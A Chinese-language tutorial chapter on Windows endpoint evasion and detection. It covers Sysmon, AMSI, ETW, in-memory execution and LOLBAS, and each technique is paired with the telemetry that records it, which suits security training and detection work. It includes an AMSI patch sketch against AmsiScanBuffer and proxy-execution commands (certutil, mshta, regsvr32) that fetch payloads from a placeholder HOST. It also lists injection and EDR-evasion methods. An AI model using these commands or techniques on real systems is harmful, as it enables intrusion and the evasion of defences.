现代终端对抗
========================================

本节导学
----------------------------------------

学完本节，你能列出 Windows 上一份完整检测栈的七层数据来源，能在开启 Sysmon 与 Defender 的实验机上执行一次代理执行并说出它会在哪几条遥测里留下记录，也能解释为什么"改一个函数返回值"在带内核遥测的终端上不再有效。前置知识是 ``windows/info`` 的进程与模块枚举、``windows/privilege`` 的令牌概念。真实工作中，攻防焦点已经从"免杀一个 exe"转向"在完整检测栈下完成目标而不触发告警"，理解检测栈比收集绕过脚本更重要。

原理
----------------------------------------

终端对抗的本质是"让行为看起来与基线一致"。检测方并不需要抓住恶意文件，只需要抓住"某进程做了它不该做的事"这个事实；攻击方所有的努力，都是让真实的因果链在遥测里断掉一段。

生活化类比：机场安检不是靠搜身，而是靠多层检查——证件（签名）、行李 X 光（静态扫描）、行为观察（用户态 hook）、全程录像（内核回调与 ETW）、临检抽查（AMSI 内容扫描）。想带东西过去，单点伪装不够，要在多层上都解释得通。

因果链是：每一条检测能力都来自一个"必须存在的系统机制"。进程要创建、模块要加载、内存要可执行、网络要连接，这些机制本身就会产生事件。因此"清除证据"的代价往往高于"不产生证据"，这也解释了为什么现代红队更强调操作节奏与工具选择，而不是对抗单个杀软。

分类与判断
----------------------------------------

按检测层分，逐层给判据：

- 静态检测：文件哈希、特征串、PE 结构异常、签名与信誉，判据是"样本是否已入库或结构可疑"。
- 用户态监控：对关键 API 的 inline hook（``NtCreateThreadEx``、``WriteProcessMemory``、``CreateRemoteThread``），判据是"目标函数入口是否被改写"。
- 内核监控：进程/线程/映像加载/注册表回调（``PsSetCreateProcessNotifyRoutine`` 等），判据是"事件是否由内核侧产生"。
- ETW：内核与用户态事件提供者，是 EDR 最主要的数据源之一，判据是"提供者会话是否被订阅"。
- AMSI：脚本与内存内容的运行时扫描接口，判据是"执行路径是否经过 ``amsi.dll``"。
- 网络侧：DNS、代理日志、TLS 指纹、JA3/JA4、C2 特征，判据是"出网是否走了可观测的通道"。
- 云查杀：可疑样本回传后的二次判定与回溯，判据是"终端是否在线"。

前置知识速查
----------------------------------------

- 事件口径：``Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 20`` 看最近遥测。
- 脚本日志：PowerShell 4104 记录脚本块内容，``Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational"`` 可查。
- 网络连接：``Get-NetTCPConnection -State Established`` 与 ``netstat -ano`` 对照进程号。
- 签名校验：``Get-AuthenticodeSignature FILE`` 与 ``sigcheck64.exe -a FILE``。

环境准备
----------------------------------------

- 靶场：Windows 10 虚拟机一台，保留 Defender 实时保护开启状态，另建实验域 ``DOMAIN.LOCAL``，域控 ``DC_IP``。
- 观测：安装 Sysmon 并加载完整配置（进程创建、网络、映像加载、注册表、进程访问全开），记录事件号口径。
- 账户：本地管理员 ``USER`` / ``PASS``，用于对照"管理员动作"与"低权限动作"的遥测差异。

分步实操
----------------------------------------

第一步：建立遥测基线
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

先知道自己被看得到什么，再谈对抗。

::

    Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 1 | Format-List
    auditpol /get /category:*

应看到：Sysmon 通道存在且记录数持续增长；``auditpol`` 给出各审计类别的成功/失败设置，进程创建（4688）是否含命令行由"审核进程创建"策略决定。

判读：若 4688 不含命令行，命令行可见性就只剩 Sysmon 事件 1 一个来源，这直接决定后续操作是否需要拆分参数。

第二步：脚本执行的可见性
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    powershell -ep bypass -c "Write-Host TEST_MARKER"
    Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 10 | Where-Object Id -eq 4104

应看到：4104 事件里出现 ``TEST_MARKER`` 原文，且带脚本块 ID 与调用栈信息。

判读：4104 是"内容级"证据，混淆脚本同样会被记录混淆后的原文。若目标已开启模块日志与转录日志，``-ep bypass`` 不减少记录，只改变执行策略判断。

第三步：AMSI 的判定来自返回值
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

AMSI（Antimalware Scan Interface）是应用与杀软之间的标准接口，PowerShell、VBScript、JScript、.NET 反射加载、VBA 宏等在执行前会把内容交给 ``amsi.dll`` 扫描。入口函数是 ``AmsiScanBuffer`` 与 ``AmsiScanString``，扫描结论由返回码决定。

::

    HMODULE h = LoadLibraryA("amsi.dll");
    FARPROC f = GetProcAddress(h, "AmsiScanBuffer");
    # 改 f 的前几字节使其直接返回 E_INVALIDARG，扫描即被跳过

应看到：真实环境里这类改动会在 Sysmon 事件 7（映像加载）与 8/10（内存访问）中留下痕迹，并在 PowerShell 日志里出现"内容已执行但无对应 4104 扫描记录"的缺口。

判读：AMSI 绕过思路通常落在"改返回码""改内存中的扫描逻辑""让内容不经过 AMSI（自定义加载器、非托管代码）""降级到不受 AMSI 覆盖的执行路径"。判据不是"弹不弹窗"，而是"扫描记录与执行记录是否匹配"。检测侧关注 ``amsi.dll`` 加载、内存页 RX 到 RW 再回 RX 的变化、以及非签名模块对 ``AmsiScanBuffer`` 的写入。另外两点常被忽略：PowerShell 默认走 AMSI，但 v2 与 v5 引擎行为不同；禁用 AMSI 需要改注册表，注册表监控可直接发现。

第四步：ETW 缺口判读
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

ETW 是 Windows 的统一遥测机制，``Microsoft-Windows-PowerShell``、``Microsoft-Windows-DotNETRuntime``、``Microsoft-Windows-Kernel-Process`` 等提供者覆盖脚本执行、程序集加载、进程与线程行为。

::

    Get-WinEvent -LogName "Microsoft-Windows-DotNETRuntime/Operational" -MaxEvents 5

应看到：提供者存在且可查询会话；运行时通道里能看到程序集加载事件。

判读：遮蔽 ETW 的常见方式是修改 ``EtwEventWrite`` 的返回，使其不写入事件。但现代 EDR 使用 ETW-TI（Threat Intelligence）提供者，这类事件来自内核侧，用户态 patch 无效。检测思路是对比"进程确实执行了"与"没有对应 ETW 事件"的缺口，并监控对 ``ntdll!EtwEventWrite`` 的写入。

第五步：内存执行形态
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

常见形态是在自身或远程进程中分配内存、写入载荷、改变页属性为可执行、创建线程或劫持已有线程执行。

::

    Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 200 | Where-Object Id -in 8,10

应看到：Sysmon 事件 8（CreateRemoteThread）与 10（ProcessAccess）记录了跨进程操作；可疑进程的模块列表里可能出现"没有对应磁盘文件"的映像。

判读：可用的隐蔽手法包括分配与执行分离（先 RW 写入再 RX 执行，避免 RWX 这一强特征）、模块踩踏（写入已加载合法 DLL 的内存空间）、线程劫持与 APC 注入（降低 ``CreateRemoteThread`` 类事件的显著性）、进程镂空与 Herpaderping（让磁盘文件与内存映像不一致）。检测关注跨进程内存写入、线程起始地址落在非映像区域（unbacked memory）、调用栈中的模块缺失（stack walking）、页属性频繁变更与大块可执行内存分配。

第六步：代理执行与 LOLBAS
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

利用系统自带的可执行文件完成下载、执行、绕过应用白名单，是当前最稳定的执行方式之一。

::

    certutil -urlcache -f http://HOST/payload.txt out.txt
    mshta http://HOST/a.hta
    regsvr32 /s /u /i:http://HOST/a.sct scrobj.dll
    wmic process call create "cmd.exe /c calc.exe"

应看到：Sysmon 事件 1 中父进程分别是 certutil、mshta、regsvr32、WMIC，命令行字段完整保留原始参数，其中 ``regsvr32`` 那条即 Squiblydoo。

判读：``rundll32``、``installutil``、``msbuild``、``bitsadmin``、``esentutl``、``expand`` 属于同一类代理执行。检测方法是对这些二进制建立命令行基线，关注网络访问与子进程链，命令行字段是最直接的判据。

第七步：凭据保护、日志与时间戳
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    Get-WinEvent -LogName Security -MaxEvents 5 | Where-Object Id -in 1102,4688
    reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v RunAsPPL

应看到：清空日志会产生 Security 1102 与 System 104，这两条本身是强告警；``RunAsPPL`` 为 1 表示 LSASS 受保护进程轻量级保护已开启，即便拿到管理员也无法直接读其内存。

判读：代码签名与信誉不代表安全，白签名加漏洞驱动（BYOVD）可关闭或削弱 EDR；驱动层面受 HVCI、驱动黑名单与微软易受攻击驱动列表约束；凭据层面有 ``RunAsPPL``、Credential Guard、DPAPI 与域备份密钥。时间戳篡改在 NTFS 的 ``$STANDARD_INFORMATION`` 与 ``$FILE_NAME`` 之间会留下不一致。PowerShell 的 4104、模块日志、转录日志常被忽略却最有价值。

验证与判读
----------------------------------------

- 成功判据：目标动作完成，且遥测里只出现与基线一致的事件类型，没有新增高价值告警（1102、104、4688 异常父进程、unbacked 可执行内存）。
- 失败先查三件事：是否 Agent 仍在实时保护下（``Get-MpComputerStatus``）；操作是否被父进程链暴露；工具是否被 AMSI 扫描到内容而不是被静态查杀。
- 缺口分析法：把"我做的动作"与"日志里的记录"逐条对齐，凡是动作有、记录无的地方，就是这一层检测被绕过的证据，也是下一轮检测要补的点。
- 红队视角的 OPSEC：明确必须落地与可完全内存化的部分，控制信标节奏（sleep/jitter）避免规律性长连接，基础设施分层（重定向器、域名分类、证书与 CDN），自留操作时间线便于复盘。

常见坑
----------------------------------------

- 绕过了 AMSI 却仍被抓：现象是执行成功但马上告警，原因是 4104 与内存遥测仍完整。
- 关闭 Defender 后测试通过：现象是本地全绿、真实环境全红，原因是关闭动作本身是高价值告警，且客户环境未必有权限关。
- 用 RWX 一次性分配：现象是立刻告警，原因是 RWX 私有内存是强特征，应改为 RW 到 RX 两步。
- 代理执行被拦：现象是 certutil 直接失败，原因是 AppLocker 或 ASR 规则限制了脚本宿主与下载行为。

练习
----------------------------------------

1. 在开启 Sysmon 的机器上执行一次 ``certutil`` 下载，写出它触发的事件号与关键字段。
2. 关闭 4688 的命令行审计，观察 Sysmon 事件 1 是否仍保留完整命令行，说明两者的关系。
3. 用 ``Get-AuthenticodeSignature`` 检查一个已签名工具的签名者，说明签名能否作为可信判据。
4. 构造一次"先 RW 后 RX"的内存写入（可在快照内用测试程序），对比一次性 RWX 分配在遥测上的差异。
5. 综合题：在 Defender 实时保护开启、Sysmon 全量记录的条件下，设计一条从下载到执行的链路，使命令行字段不含可疑关键字，并说明仍会留下的两处痕迹。

小结
----------------------------------------

原理是"每个检测能力都依附于一个必须存在的系统机制"，判据是"动作与遥测是否对得上"，动作是先测基线、再按层选择代价最小的路径并接受残余痕迹。

参考链接
----------------------------------------

- `MITRE ATT&CK TA0005 Defense Evasion <https://attack.mitre.org/tactics/TA0005/>`_
- `LOLBAS <https://lolbas-project.github.io/>`_
- `Sysmon <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon>`_
- `AMSI 官方文档 <https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal>`_
